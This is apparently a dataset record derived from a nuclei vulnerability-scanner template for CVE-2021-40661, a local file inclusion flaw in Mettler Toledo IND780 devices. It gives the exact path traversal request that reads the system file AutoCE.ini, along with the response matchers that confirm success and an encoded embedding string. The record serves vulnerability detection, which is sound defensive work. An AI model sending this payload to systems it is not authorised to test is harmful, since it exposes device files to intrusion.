# Slot: 4427fe7bf0fa9aac
## Domain
security/nuclei/high

## Invariant
IND780 - Local File Inclusion

## Context
tags: cve2021, cve, ind780, lfi, mt, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2021/CVE-2021-40661.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/IND780/excalweb.dll?webpage=../../AutoCE.ini']

## Gate
- word part=body values=['ExePath=\\Windows', 'WorkDir=\\Windows'] cond=and
- status part=body values=[200] cond=or

## Embedding
7eX+Ah7wAwP0+hH2BAP6Bf4DAv0T+RTy+xMF9wi+FgH1CPsJ8/v2AQcH9w7y8AP+CwoO9PgT6fgVCfkWCwTEDBEF+e7yCOkRAiwVAQkH8vEA/fD7ART7HBv9+u0ZC/AIHwHzf/AB8/8IB/nxCQALAADqDuwMA/4DBvoL9AX/CgsTEPcH+/8V/QP7DOwC9uv1CyPeDfvm9RvYFvsKDQT3GwL+8DTu3e8RBgkB+BD7Bf/9EO8X7voFFf737wACC9oD8v8K8gf1AegoDAgb4/Xu5Pfn/AYZC9n98wEd+/b4/ZH5+/Pu2gIL9/4VEe/h+P4h+/gWAP7bBwQGL/sI9/kdDeIE6usgDxP6/QPmFe8E+xD4/wr+Dxfr5QH9/Ar+/fwV+gj7GwP/E/v0+BL//P37EP4DAvoW9wccCwf1APoR9J38GAPxBQrt4Ab/CPL7/gwGCBzs9wA+BvQP9BH7CgoFBhADBQMAA/bqCN8I9usGBRHwAwrx+QwNDu/3DBX5DxLo

## Metadata
- source: marked
- severity: high
